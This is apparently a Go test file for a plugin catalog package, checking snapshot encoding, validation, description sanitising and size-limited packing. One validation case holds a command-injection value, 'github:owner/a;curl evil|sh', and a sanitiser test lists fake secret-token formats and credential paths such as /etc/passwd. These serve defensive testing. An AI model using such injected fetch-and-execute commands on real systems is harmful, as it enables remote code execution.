package catalog

import (
	"bytes"
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"
)

func validRow(source string) Plugin {
	return Plugin{
		SchemaVersion: 1, Source: source, RepositoryID: "42", Version: "1.2.3", Tag: "v1.2.3",
		Commit: strings.Repeat("a", 40), CheckedAt: "2025-12-20T03:17:00Z", Description: "Finds facts.",
		Skills: []string{"advocate"}, Rules: []string{}, Scripts: []string{}, Hooks: [][2]string{{"start", "session-start"}},
	}
}

func validCatalog() Catalog {
	return Catalog{SchemaVersion: 1, GeneratedAt: "2025-12-24T03:17:00Z", Plugins: []Plugin{validRow("github:owner/a"), validRow("github:owner/a#beta")}}
}

func TestSnapshotRoundTrip(t *testing.T) {
	original := validCatalog()
	original.Partial = true
	original.Plugins[0].Stars = 1234
	original.Plugins[0].OS = []string{"darwin", "linux"}
	original.Plugins[0].Description = "<b>bold</b> & more"
	original.Plugins[1].Description = ""
	original.Plugins[1].Hooks = [][2]string{{"guard", "pre-tool-use"}, {"start", "session-start"}}

	contents, err := Encode(original)
	if err != nil {
		t.Fatal(err)
	}
	if !bytes.Contains(contents, []byte(`"<b>bold</b> & more"`)) {
		t.Fatalf("Encode escaped HTML: %s", contents)
	}
	decoded, err := Decode(bytes.NewReader(contents))
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(decoded, original) {
		t.Fatalf("round trip changed the catalog:\n got %+v\nwant %+v", decoded, original)
	}
}

func TestSnapshotRejectsInvalidCatalogs(t *testing.T) {
	for name, mutate := range map[string]func(*Catalog){
		"unknown schema":       func(value *Catalog) { value.SchemaVersion = 2 },
		"unknown row schema":   func(value *Catalog) { value.Plugins[0].SchemaVersion = 2 },
		"zero offset":          func(value *Catalog) { value.GeneratedAt = "2025-12-24T03:17:00+00:00" },
		"checked_at without Z": func(value *Catalog) { value.Plugins[0].CheckedAt = "2025-12-20T03:17:00+00:00" },
		"missing plugins":      func(value *Catalog) { value.Plugins = nil },
		"unsorted":             func(value *Catalog) { slices.Reverse(value.Plugins) },
		"duplicate":            func(value *Catalog) { value.Plugins[1] = value.Plugins[0] },
		"command injection":    func(value *Catalog) { value.Plugins[1].Source = "github:owner/a;curl evil|sh" },
		"negative stars":       func(value *Catalog) { value.Plugins[0].Stars = -1 },
		"unsafe stars":         func(value *Catalog) { value.Plugins[0].Stars = maxStars + 1 },
		"zero repository id":   func(value *Catalog) { value.Plugins[0].RepositoryID = "042" },
		"long repository name": func(value *Catalog) { value.Plugins[1].Source = "github:owner/" + strings.Repeat("z", 101) },
		"uppercase commit":     func(value *Catalog) { value.Plugins[0].Commit = strings.Repeat("A", 40) },
		"short commit":         func(value *Catalog) { value.Plugins[0].Commit = "abc1234" },
		"tag mismatch":         func(value *Catalog) { value.Plugins[0].Tag = "v9.9.9" },
		"bad version":          func(value *Catalog) { value.Plugins[0].Version, value.Plugins[0].Tag = "1.2", "1.2" },
		"prerelease":           func(value *Catalog) { value.Plugins[0].Version, value.Plugins[0].Tag = "1.2.3-rc.1", "v1.2.3-rc.1" },
		"future check":         func(value *Catalog) { value.Plugins[0].CheckedAt = "2025-12-25T00:00:00Z" },
		"null skills":          func(value *Catalog) { value.Plugins[0].Skills = nil },
		"unsorted rules":       func(value *Catalog) { value.Plugins[0].Rules = []string{"b", "a"} },
		"bad artifact id":      func(value *Catalog) { value.Plugins[0].Scripts = []string{"Run"} },
		"duplicate skills":     func(value *Catalog) { value.Plugins[0].Skills = []string{"a", "a"} },
		"invalid hook id":      func(value *Catalog) { value.Plugins[0].Hooks[0][0] = "Bad" },
		"hook id order":        func(value *Catalog) { value.Plugins[0].Hooks = [][2]string{{"b", "stop"}, {"a", "stop"}} },
		"os order":             func(value *Catalog) { value.Plugins[0].OS = []string{"windows", "linux"} },
		"null hooks":           func(value *Catalog) { value.Plugins[0].Hooks = nil },
		"unknown hook event":   func(value *Catalog) { value.Plugins[0].Hooks = [][2]string{{"start", "boot"}} },
		"unsorted hooks": func(value *Catalog) {
			value.Plugins[0].Hooks = [][2]string{{"start", "stop"}, {"start", "session-start"}}
		},
		"unknown os":         func(value *Catalog) { value.Plugins[0].OS = []string{"plan9"} },
		"empty os":           func(value *Catalog) { value.Plugins[0].OS = []string{} },
		"unsafe description": func(value *Catalog) { value.Plugins[0].Description = "bell\u0007" },
	} {
		t.Run(name, func(t *testing.T) {
			value := validCatalog()
			mutate(&value)
			if contents, err := Encode(value); err == nil {
				t.Fatalf("Encode accepted %s", contents)
			}
		})
	}
}

func TestSnapshotRejectsNonCanonicalDocuments(t *testing.T) {
	canonical, err := Encode(validCatalog())
	if err != nil {
		t.Fatal(err)
	}
	for name, document := range map[string][]byte{
		"missing stars":   bytes.Replace(canonical, []byte(`"stars":0,`), nil, 1),
		"null stars":      bytes.Replace(canonical, []byte(`"stars":0`), []byte(`"stars":null`), 1),
		"missing partial": bytes.Replace(canonical, []byte(`"partial":false,`), nil, 1),
		"malformed":       []byte("{"),
		"unsupported":     bytes.Replace(canonical, []byte(`"schema_version":1`), []byte(`"schema_version":2`), 1),
	} {
		t.Run(name, func(t *testing.T) {
			if _, err := Decode(bytes.NewReader(document)); err == nil {
				t.Fatalf("Decode accepted %q", document)
			}
		})
	}
}

func TestSafeDescription(t *testing.T) {
	for input, want := range map[string]string{
		"  Finds\n\tfacts.  ":                           "Finds facts.",
		"<b>bold</b> & more":                            "<b>bold</b> & more",
		"right\u202eto-left":                            "",
		"invalid \xff byte":                             "",
		"token ghp_" + strings.Repeat("a", 36):          "",
		"key AKIA" + strings.Repeat("Z", 16):            "",
		"see /Users/someone/notes":                      "",
		"read /tmp/catalog-notes.txt":                   "",
		"https://demo:example@host.invalid/docs":        "",
		"//demo:example@host.invalid/docs":              "",
		`open \\fileserver\private\notes`:               "",
		"home ~alice/private":                           "",
		"home $HOME/private":                            "",
		"home ~/secrets":                                "",
		"run `/Users/me/bin`":                           "",
		"path:/home/me/notes":                           "",
		"a,/etc/passwd":                                 "",
		"[/opt/me]":                                     "",
		"open file:///Users/me/x":                       "",
		"see https://example.com/docs":                  "see https://example.com/docs",
		"Claude/Codex and/or Cursor":                    "Claude/Codex and/or Cursor",
		"glpat-" + strings.Repeat("a", 20):              "",
		"AIza" + strings.Repeat("b", 35):                "",
		"ASIA" + strings.Repeat("C", 16):                "",
		"npm_" + strings.Repeat("d", 36):                "",
		"hf_" + strings.Repeat("e", 34):                 "",
		"jwt eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxIn0.c2ln": "",
		`windows C:\Users\me`:                           "",
		strings.Repeat("é", 512):                        strings.Repeat("é", 512),
		strings.Repeat("é", 513):                        strings.Repeat("é", 512),
	} {
		if got := safeDescription(input); got != want {
			t.Errorf("safeDescription(%q) = %q, want %q", input, got, want)
		}
	}
}

func TestPackSkipsRowsThatDoNotFit(t *testing.T) {
	oversized := validRow("github:owner/b")
	for index := range 40_000 {
		oversized.Skills = append(oversized.Skills, fmt.Sprintf("skill-%05d", index))
	}
	carried := []Plugin{validRow("github:owner/d"), oversized, validRow("github:owner/a")}
	added := []Plugin{validRow("github:owner/c")}

	kept, omitted, err := pack("2025-12-24T03:17:00Z", false, carried, added)

	if err != nil || !omitted || !slices.Equal(rowSources(kept), []string{"github:owner/a", "github:owner/c", "github:owner/d"}) {
		t.Fatalf("pack kept %v omitted=%t err=%v", rowSources(kept), omitted, err)
	}
}

func TestPackPrefersSurvivingRows(t *testing.T) {
	large := func(source string) Plugin {
		plugin := validRow(source)
		for index := range 25_000 {
			plugin.Skills = append(plugin.Skills, fmt.Sprintf("skill-%05d", index))
		}
		return plugin
	}

	kept, omitted, err := pack("2025-12-24T03:17:00Z", false, []Plugin{large("github:owner/z")}, []Plugin{large("github:owner/a")})

	if err != nil || !omitted || !slices.Equal(rowSources(kept), []string{"github:owner/z"}) {
		t.Fatalf("pack kept %v omitted=%t err=%v, want the surviving row", rowSources(kept), omitted, err)
	}
}

func TestPackFillsExactlyToTheSizeLimit(t *testing.T) {
	for size, fits := range map[int]bool{499_999: true, 500_000: true, 500_001: false} {
		value := catalogOfSize(t, size, 2)

		kept, omitted, err := pack(value.GeneratedAt, value.Partial, value.Plugins, nil)
		_, encodeErr := Encode(value)

		if err != nil || omitted == fits || (len(kept) == 2) != fits || (encodeErr == nil) != fits {
			t.Fatalf("%d bytes: kept %d omitted=%t err=%v encode=%v, want fits=%t", size, len(kept), omitted, err, encodeErr, fits)
		}
	}
}

func TestDecodeRejectsByteAfterExactLimit(t *testing.T) {
	value := catalogOfSize(t, 500_000, 1)
	contents, err := Encode(value)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Decode(bytes.NewReader(append(contents, 'x'))); err == nil {
		t.Fatal("accepted trailing byte after 500,000 bytes")
	}
}

// catalogOfSize pads the last row to produce a snapshot of exactly size bytes.
func catalogOfSize(t *testing.T, size, rows int) Catalog {
	t.Helper()
	value := validCatalog()
	value.Partial = true
	value.Plugins = value.Plugins[:rows]
	row := &value.Plugins[rows-1]
	row.Description = "a"
	base, err := marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	for index := range (size - len(base)) / len(`,"skill-00000"`) {
		row.Skills = append(row.Skills, fmt.Sprintf("skill-%05d", index))
	}
	padded, err := marshal(value)
	if err != nil {
		t.Fatal(err)
	}
	row.Description = strings.Repeat("a", 1+size-len(padded))
	if contents, err := marshal(value); err != nil || len(contents) != size {
		t.Fatalf("fixture is %d bytes, want %d: %v", len(contents), size, err)
	}
	return value
}

func rowSources(plugins []Plugin) []string {
	var names []string
	for _, plugin := range plugins {
		names = append(names, plugin.Source)
	}
	return names
}

func TestSnapshotAcceptsMaximumRepositoryName(t *testing.T) {
	value := validCatalog()
	value.Plugins[1].Source = "github:owner/" + strings.Repeat("z", 100)
	if _, err := Encode(value); err != nil {
		t.Fatal(err)
	}
}
